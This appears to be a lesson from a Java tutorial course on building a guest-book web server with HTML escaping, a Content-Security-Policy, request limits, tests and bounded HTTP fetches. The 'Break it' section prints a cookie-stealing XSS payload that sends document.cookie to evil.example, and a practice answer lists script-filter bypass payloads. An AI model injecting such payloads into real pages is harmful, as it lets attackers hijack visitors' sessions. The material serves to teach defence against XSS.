---
title: "JV14: A web server and a client"
group: "Part 3: Facing the internet"
summary: Answer browsers with Java's own web server, fetch pages safely, and stop a guest book entry from running code in other people's browsers.
decks: [java, http-status-codes]
---
## What you'll build

A guest book that everyone can write in, and that nobody can misuse:

```text
$ curl -d "Lovely shop!" http://localhost:8080/
Thank you
```

```text
$ curl -d "<script>alert(1)</script>" http://localhost:8080/ ; curl http://localhost:8080/
Thank you
<!DOCTYPE html>
<title>Guest book</title>
<ul>
<li>&lt;script&gt;alert(1)&lt;/script&gt;</li>
<li>Lovely shop!</li>
</ul>
```

## What you'll learn

- What a browser and a server say to each other
- Write a server with the one that comes with Java
- Show text from strangers in a page
- Fetch something from another server, with limits
- **Secure habit 15:** escape where you show it

## Request and response

A browser sends a **request**, and the server sends a **response**. Both are mostly text:

```http
POST / HTTP/1.1
Host: localhost:8080
Content-Length: 12

Lovely shop!
```

The first line has the **method** and the **path**. Then come **headers**, an empty line, and the **body**. `GET` asks for something, `POST` sends something. The response starts with a number:

| Number | Means |
|---|---|
| 200, 201 | fine; fine, and something new was made |
| 400, 413 | your request is wrong; it's too large |
| 404, 405 | there's nothing here; not with this method |
| 500 | the server made a mistake |

**Everything** in a request comes from outside: the path, the headers and the body. A browser is polite. An attacker doesn't use a browser, but writes the request by hand, as `curl` does.

## Break it: the entry that takes over

A guest book puts the entries between the tags of its page:

```java
package guestbook;

import java.util.List;

/** Don't copy this one. */
class Naive {
    public static void main(String[] args) {
        List<String> entries = List.of("Lovely shop!", "<script>location='https://evil.example/?c='+document.cookie</script>");
        System.out.println("<ul>");
        for (String entry : entries) {
            System.out.println("<li>" + entry + "</li>");
        }
        System.out.println("</ul>");
    }
}
```

```text
$ java -cp target/classes guestbook.Naive
<ul>
<li>Lovely shop!</li>
<li><script>location='https://evil.example/?c='+document.cookie</script></li>
</ul>
```

To the browser of the next visitor, the second entry isn't text. It's a **program**, and it runs with the rights of your site. This one sends the visitor's cookie to the attacker, who is then signed in as that visitor. It's called **cross-site scripting**, XSS for short. If the visitor is the administrator, the site belongs to the attacker.

You've seen the cause before, in a log in JV2 and in a database in JV13: text from outside landed where it's read as a command.

## Secure habit 15: escape where you show it

> [!TIP]
> Store what people wrote as they wrote it. At the moment you put it **into** a page, turn every character with a special meaning into one that only looks like it.

In HTML, `<` becomes `&lt;`. The browser shows a `<`, and never thinks of a tag:

```java
package guestbook;

/** Makes text safe to show inside an HTML element or a quoted attribute. */
final class Html {
    private Html() {}

    static String escape(String text) {
        StringBuilder out = new StringBuilder(text.length() + 16);
        for (int i = 0; i < text.length(); i++) {
            char c = text.charAt(i);
            switch (c) {
                case '&' -> out.append("&amp;");
                case '<' -> out.append("&lt;");
                case '>' -> out.append("&gt;");
                case '"' -> out.append("&quot;");
                case '\'' -> out.append("&#39;");
                default -> out.append(c);
            }
        }
        return out.toString();
    }
}
```

Why not do it when the text comes in? Because you don't know yet where it will be shown. In a page it needs this treatment, in an e-mail or a PDF another one, and `Zoë & Bob` in the database should stay `Zoë & Bob`.

> [!PITFALL]
> This is right **between tags** and inside **quoted attributes**. It isn't enough inside `<script>`, inside a style, or for an address in `href`, where `javascript:...` would still work. Don't put text from strangers there. In larger projects, use a template engine that escapes by itself, and never switch that off.

## Build the server

```java
package guestbook;

import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpServer;
import java.io.IOException;
import java.lang.System.Logger.Level;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.util.ArrayDeque;
import java.util.Deque;

/** A guest book: GET / shows it, POST / adds the text in the body. */
public class GuestbookServer implements AutoCloseable {
    static final int MAX_BODY = 500;
    static final int MAX_ENTRIES = 100;

    private static final System.Logger LOG = System.getLogger("guestbook");

    private final HttpServer server;
    private final Deque<String> entries = new ArrayDeque<>();

    public GuestbookServer(int port) throws IOException {
        server = HttpServer.create(new InetSocketAddress(InetAddress.getLoopbackAddress(), port), 0);
        server.createContext("/", this::handle);
        server.start();
    }

    public int port() {
        return server.getAddress().getPort();
    }

    private void handle(HttpExchange request) throws IOException {
        try (request) {
            try {
                if (!request.getRequestURI().getPath().equals("/")) {
                    answer(request, 404, "Not found");
                } else if (request.getRequestMethod().equals("GET")) {
                    answer(request, 200, page());
                } else if (request.getRequestMethod().equals("POST")) {
                    add(request);
                } else {
                    answer(request, 405, "Only GET and POST");
                }
            } catch (RuntimeException e) {
                LOG.log(Level.ERROR, "request failed", e);
                answer(request, 500, "Something went wrong");
            }
        }
    }

    private void add(HttpExchange request) throws IOException {
        byte[] body = request.getRequestBody().readNBytes(MAX_BODY + 1);
        if (body.length > MAX_BODY) {
            answer(request, 413, "At most " + MAX_BODY + " bytes, please");
            return;
        }
        String text = new String(body, StandardCharsets.UTF_8).strip();
        if (text.isEmpty()) {
            answer(request, 400, "Please write something");
            return;
        }
        if (entries.size() == MAX_ENTRIES) {
            entries.removeLast();
        }
        entries.addFirst(text);
        answer(request, 201, "Thank you");
    }

    private String page() {
        StringBuilder html = new StringBuilder("<!DOCTYPE html>\n<title>Guest book</title>\n<ul>\n");
        for (String entry : entries) {
            html.append("<li>").append(Html.escape(entry)).append("</li>\n");
        }
        return html.append("</ul>\n").toString();
    }

    private static void answer(HttpExchange request, int status, String text) throws IOException {
        byte[] bytes = text.getBytes(StandardCharsets.UTF_8);
        var headers = request.getResponseHeaders();
        headers.set("Content-Type", (status == 200 ? "text/html" : "text/plain") + "; charset=utf-8");
        headers.set("Content-Security-Policy", "default-src 'none'; frame-ancestors 'none'");
        headers.set("X-Content-Type-Options", "nosniff");
        request.sendResponseHeaders(status, bytes.length);
        request.getResponseBody().write(bytes);
    }

    @Override
    public void close() {
        server.stop(0);
    }
}
```

- **`getLoopbackAddress()`** means that only this computer can reach the server. That's right while you learn. A server for others belongs behind one that speaks HTTPS, so that nobody can read along.
- **`handle`** knows one path and two methods, and refuses the rest. That's habit 3 for requests.
- **`readNBytes(MAX_BODY + 1)`** reads no more than needed to know that it's too much. The `Content-Length` header would tell you too, but the stranger wrote it.
- **At most 100 entries**, the oldest go first.
- **`catch (RuntimeException e)`** is the outer edge from JV8. The visitor reads "Something went wrong", and the log gets the rest.
- **`Content-Security-Policy`** is the second wall. It tells the browser: load nothing, run nothing. If somebody forgets to escape one day, the script still doesn't run.
- **`nosniff`** stops the browser from guessing that a text might be a page.

Java's built-in server handles one request after another, unless you tell it otherwise. So nobody can change `entries` while somebody else reads it. JV15 changes that.

```java
package guestbook;

import java.io.IOException;

public class Main {
    public static void main(String[] args) throws IOException {
        // The server runs until you stop the program with Ctrl+C.
        GuestbookServer server = new GuestbookServer(8080);
        System.out.println("Open http://localhost:" + server.port());
    }
}
```

## Test it from outside

The test starts a real server on a free port (0 means "pick one") and talks to it like a visitor:

```java
package guestbook;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import java.io.IOException;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpRequest.BodyPublishers;
import java.net.http.HttpResponse;
import java.net.http.HttpResponse.BodyHandlers;
import java.time.Duration;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;

class GuestbookTest {
    GuestbookServer server;
    HttpClient client;

    @BeforeEach
    void start() throws IOException {
        server = new GuestbookServer(0);
        client = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(2)).build();
    }

    @AfterEach
    void stop() {
        client.close();
        server.close();
    }

    private HttpResponse<String> send(String method, String path, String body) throws Exception {
        HttpRequest request = HttpRequest.newBuilder(URI.create("http://localhost:" + server.port() + path))
                .timeout(Duration.ofSeconds(5))
                .method(method, body == null ? BodyPublishers.noBody() : BodyPublishers.ofString(body))
                .build();
        return client.send(request, BodyHandlers.ofString());
    }

    @Test
    void showsWhatWasWritten() throws Exception {
        assertEquals(201, send("POST", "/", "Lovely shop, Zoë!").statusCode());
        HttpResponse<String> page = send("GET", "/", null);
        assertEquals(200, page.statusCode());
        assertTrue(page.body().contains("<li>Lovely shop, Zoë!</li>"));
    }

    @Test
    void aScriptIsOnlyText() throws Exception {
        send("POST", "/", "<script>alert('hi')</script> & \"more\"");
        String page = send("GET", "/", null).body();
        assertFalse(page.contains("<script"));
        assertTrue(page.contains("&lt;script&gt;alert(&#39;hi&#39;)&lt;/script&gt; &amp; &quot;more&quot;"));
    }

    @Test
    void tellsTheBrowserToRunNoScripts() throws Exception {
        var policy = send("GET", "/", null).headers().firstValue("Content-Security-Policy");
        assertTrue(policy.orElseThrow().contains("default-src 'none'"));
    }

    @Test
    void refusesWhatItDoesNotWant() throws Exception {
        assertEquals(413, send("POST", "/", "x".repeat(501)).statusCode());
        assertEquals(201, send("POST", "/", "x".repeat(500)).statusCode());
        assertEquals(400, send("POST", "/", "   ").statusCode());
        assertEquals(404, send("GET", "/admin", null).statusCode());
        assertEquals(405, send("DELETE", "/", null).statusCode());
    }

    @Test
    void keepsOnlyTheNewestEntries() throws Exception {
        for (int i = 0; i < 105; i++) {
            send("POST", "/", "entry " + i + ".");
        }
        String page = send("GET", "/", null).body();
        assertFalse(page.contains("entry 4."));
        assertTrue(page.contains("entry 5.") && page.contains("entry 104."));
    }
}
```

```text
$ mvn test
[INFO] Tests run: 5, Failures: 0, Errors: 0, Skipped: 0
[INFO] BUILD SUCCESS
```

## Your program as a visitor

`HttpClient` fetches things from other servers. The other server is a stranger too. It can be slow, silent, or send without end:

```java
import java.net.http.*;

void main(String[] args) throws Exception {
    try (HttpClient client = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(3)).build()) {
        HttpRequest request = HttpRequest.newBuilder(URI.create(args[0]))
                .timeout(Duration.ofSeconds(5))
                .build();
        HttpResponse<InputStream> response = client.send(request, HttpResponse.BodyHandlers.ofInputStream());
        try (InputStream body = response.body()) {
            byte[] start = body.readNBytes(100_000);
            IO.println(response.statusCode() + ", " + start.length + " bytes");
        }
    }
}
```

The module `java.net.http` isn't among the things that a compact file knows by itself, so it has an `import`. There are three limits: 3 seconds to connect, 5 seconds until the answer starts, and 100,000 bytes of it. Without them, one broken server somewhere in the world can hold up yours. There's no limit yet on how long the bytes may take to trickle in. The second practice in JV15 shows how to put one around any task.

> [!PITFALL]
> Never fetch an address that a visitor typed, not even for a preview picture. Your server can reach machines that the visitor can't, such as the database next door or the settings page of your cloud provider. This attack is called **SSRF**. If you need such a feature, allow only certain hosts from a list.

## Practice

**1.** Add a line to each entry with the time it was written, in UTC. Where do you get the time from?

:::solution
Make a record and let the constructor take a `Clock`, as in JV12:

```java
private record Entry(String text, Instant at) {}

entries.addFirst(new Entry(text, clock.instant()));

html.append("<li>").append(Html.escape(entry.text())).append(" <small>")
        .append(entry.at().truncatedTo(ChronoUnit.MINUTES)).append("</small></li>\n");
```

The time comes from your own clock and has only digits and a few signs, so it doesn't need escaping. Doing it anyway costs nothing, and saves the thinking.
:::

**2.** Somebody suggests: "Just remove `<script>` from the entries." Find an entry that beats this.

:::answer
`<img src=x onerror=alert(1)>` runs code without the word. `<scr<script>ipt>` becomes `<script>` once the middle is taken out. And `<SCRIPT>` is written differently. It's the same story as with `../` in JV9: don't repair, escape.
:::

**3.** Your page has a form that deletes an entry with `POST /delete`. A signed-in administrator visits another website, and that site makes their browser send the same request. What happens?

:::answer
The browser sends the administrator's cookie along, so the entry is deleted. This is **cross-site request forgery**, CSRF. Two things help together: cookies marked `SameSite=Lax` or `Strict`, and a secret random value in each form (from `SecureRandom`) that the server checks. Another site can't read that value.
:::

## Quick reference

| Task | How |
|---|---|
| Start a server | `HttpServer.create(address, 0)`, `createContext`, `start` |
| Method, path | `getRequestMethod()`, `getRequestURI().getPath()` |
| Body with a limit | `getRequestBody().readNBytes(max + 1)` |
| Answer | `sendResponseHeaders(200, length)`, then write |
| Show a stranger's text | `Html.escape(text)` |
| Fetch | `HttpClient` with `connectTimeout` and `timeout` |

## Self-check

**Q1.** Why isn't it enough to check the length of the text in the form with JavaScript?

:::answer
That check runs in the visitor's browser, and an attacker doesn't use your form. It's a kindness to honest people. The check that counts is on the server.
:::

**Q2.** Why do you escape on the way out and not on the way in?

:::answer
Because the right way to escape depends on where the text is shown, and you only know that when you show it.
:::

**Q3.** You escape everything. Why send a `Content-Security-Policy` as well?

:::answer
For the day somebody forgets it in one place. The browser then still refuses to run the script. Two walls, because each can fail.
:::

## Checkpoint

Strangers can write on your page, and that's all they can do. Next: [many visitors at once](/tracks/java-foundations/jv15-many-at-once), and a hundred seats that are sold almost ten thousand times.
